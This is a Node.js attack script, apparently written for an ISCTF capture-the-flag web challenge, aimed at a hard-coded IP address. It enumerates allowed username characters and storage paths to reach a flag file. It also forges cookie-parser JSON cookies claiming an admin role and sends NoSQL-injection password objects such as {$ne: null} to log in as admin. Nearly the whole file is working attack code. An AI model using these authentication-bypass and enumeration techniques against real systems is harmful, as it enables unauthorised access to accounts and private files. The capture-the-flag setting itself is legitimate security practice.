// probe68: 字符集映射 / 静态桶目录 / Allow 头 / cookie-parser JSON cookie
import http from 'node:http';

const HOST = '110.42.47.164';
const PORT = Number(process.argv[2] || 32073);

const raw = (path, { method = 'GET', headers = {}, body = null } = {}) =>
  new Promise((resolve, reject) => {
    const req = http.request({ host: HOST, port: PORT, path, method, headers }, (res) => {
      let d = '';
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, text: d, h: res.headers }));
    });
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });

const jpost = (p, obj) => raw(p, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(obj) });

(async () => {
  console.log(`target ${HOST}:${PORT}`);

  // 拿一个自己的 guest sid
  const u0 = 'p68' + Math.random().toString(36).slice(2, 8);
  const r0 = await jpost('/api/register', { username: u0, password: 'Passw0rd!' });
  const sid = (r0.h['set-cookie'] || []).join(';').match(/sid=([0-9a-f]+)/)?.[1];
  console.log(`guest sid=${sid}  me=${(await raw('/api/me', { headers: { cookie: `sid=${sid}` } })).text.trim()}`);

  console.log('\n=== A) username 字符集映射（每个可打印 ASCII → 200/400/409）');
  const allowed = [], denied = [], exists = [];
  for (let c = 0x20; c <= 0x7e; c++) {
    const ch = String.fromCharCode(c);
    const name = 'z' + ch + 'z' + Math.random().toString(36).slice(2, 5);
    const r = await jpost('/api/register', { username: name, password: 'x' });
    if (r.status === 200) allowed.push(ch);
    else if (r.status === 409) exists.push(ch);
    else denied.push(ch);
  }
  console.log('  200 ALLOWED : [' + allowed.join('') + ']');
  console.log('  409 EXISTS  : [' + exists.join('') + ']');
  console.log('  400 DENIED  : [' + denied.join('') + ']');
  for (const t of ['ä', 'ñ', 'Ａ', '１', '٢', '　', '\u200b', '\u00a0']) {
    const r = await jpost('/api/register', { username: 'z' + t + 'z', password: 'x' });
    console.log(`  unicode ${JSON.stringify(t)} -> ${r.status}`);
  }
  for (const t of ['111', '123', '2026', '000', '999']) {
    const r = await jpost('/api/register', { username: t, password: 'x' });
    console.log(`  digits ${t} -> ${r.status}`);
  }

  console.log('\n=== B) 桶目录/静态路径变体（不经 /cos）');
  const paths = [
    '/blog-assets-1250000000/flag-part2.txt',
    '/blog-assets-1250000000/',
    '/blog-assets-1250000000',
    '/buckets/blog-assets-1250000000/flag-part2.txt',
    '/bucket/blog-assets-1250000000/flag-part2.txt',
    '/objects/blog-assets-1250000000/flag-part2.txt',
    '/object/blog-assets-1250000000/flag-part2.txt',
    '/storage/blog-assets-1250000000/flag-part2.txt',
    '/data/blog-assets-1250000000/flag-part2.txt',
    '/files/blog-assets-1250000000/flag-part2.txt',
    '/static/blog-assets-1250000000/flag-part2.txt',
    '/assets/blog-assets-1250000000/flag-part2.txt',
    '/upload/blog-assets-1250000000/flag-part2.txt',
    '/uploads/blog-assets-1250000000/flag-part2.txt',
    '/cos-assets/blog-assets-1250000000/flag-part2.txt',
    '/_/blog-assets-1250000000/flag-part2.txt',
    '/cos/blog-assets-1250000000/flag-part2.txt',
    '/cos/blog-assets-1250000000/flag-part2.txt?download=1',
    '/cos/blog-assets-1250000000/flag-part2.txt?response-content-type=text/plain',
  ];
  for (const p of paths) {
    const r = await raw(p, { headers: { cookie: `sid=${sid}` } });
    console.log(`  ${String(r.status).padEnd(4)} ${p}  ${r.text.slice(0, 70).replace(/\s+/g, ' ')}`);
  }

  console.log('\n=== C) 405 的 Allow 头 + OPTIONS');
  for (const [p, m] of [['/', 'POST'], ['/api', 'POST'], ['/api/', 'POST'], ['/cos/x/y', 'OPTIONS'], ['/cos/x/y', 'POST'], ['/api/me', 'OPTIONS'], ['/', 'OPTIONS']]) {
    const r = await raw(p, { method: m, body: m === 'OPTIONS' ? null : 'x' });
    console.log(`  ${m.padEnd(8)} ${p.padEnd(11)} ${r.status} allow=${JSON.stringify(r.h.allow)} body=${r.text.slice(0, 50).replace(/\s+/g, ' ')}`);
  }

  console.log('\n=== D) cookie-parser JSON / signed cookie 语法打 /cos 与 /api/me');
  const cks = [
    `sid=j:{"role":"admin","username":"admin"}`,
    `sid=j%3A%7B%22role%22%3A%22admin%22%7D`,
    `sid=j:{"role":"admin"}`,
    `sid=s:${sid}`,
    `sid=s%3A${sid}`,
    `sid=${sid},role=admin`,
    `sid[]=${sid}`,
    `sid[role]=admin`,
    `sid=${encodeURIComponent('{"role":"admin"}')}`,
  ];
  for (const c of cks) {
    const me = await raw('/api/me', { headers: { cookie: c } });
    const cos = await raw('/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: c } });
    console.log(`  ${c.slice(0, 46).padEnd(48)} me=${me.status} cos=${cos.status}/${cos.text.length}`);
  }

  console.log('\n=== E) 登录 admin 时把 password 传成对象/数组（loose compare 探测）');
  for (const pw of [{ $ne: null }, { $ne: 'x' }, ['Passw0rd!'], { toString: true }, 1, true, 0]) {
    const r = await jpost('/api/login', { username: 'admin', password: pw });
    console.log(`  pw=${JSON.stringify(pw).slice(0, 30).padEnd(32)} -> ${r.status} ${r.text.slice(0, 60)}`);
  }

  // 最终检查：任何地方出现 ISCTF
  const fin = await raw('/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: `sid=${sid}` } });
  if (fin.text.includes('ISCTF')) console.log('\n%%%% FLAG %%%%\n' + fin.text);
})();
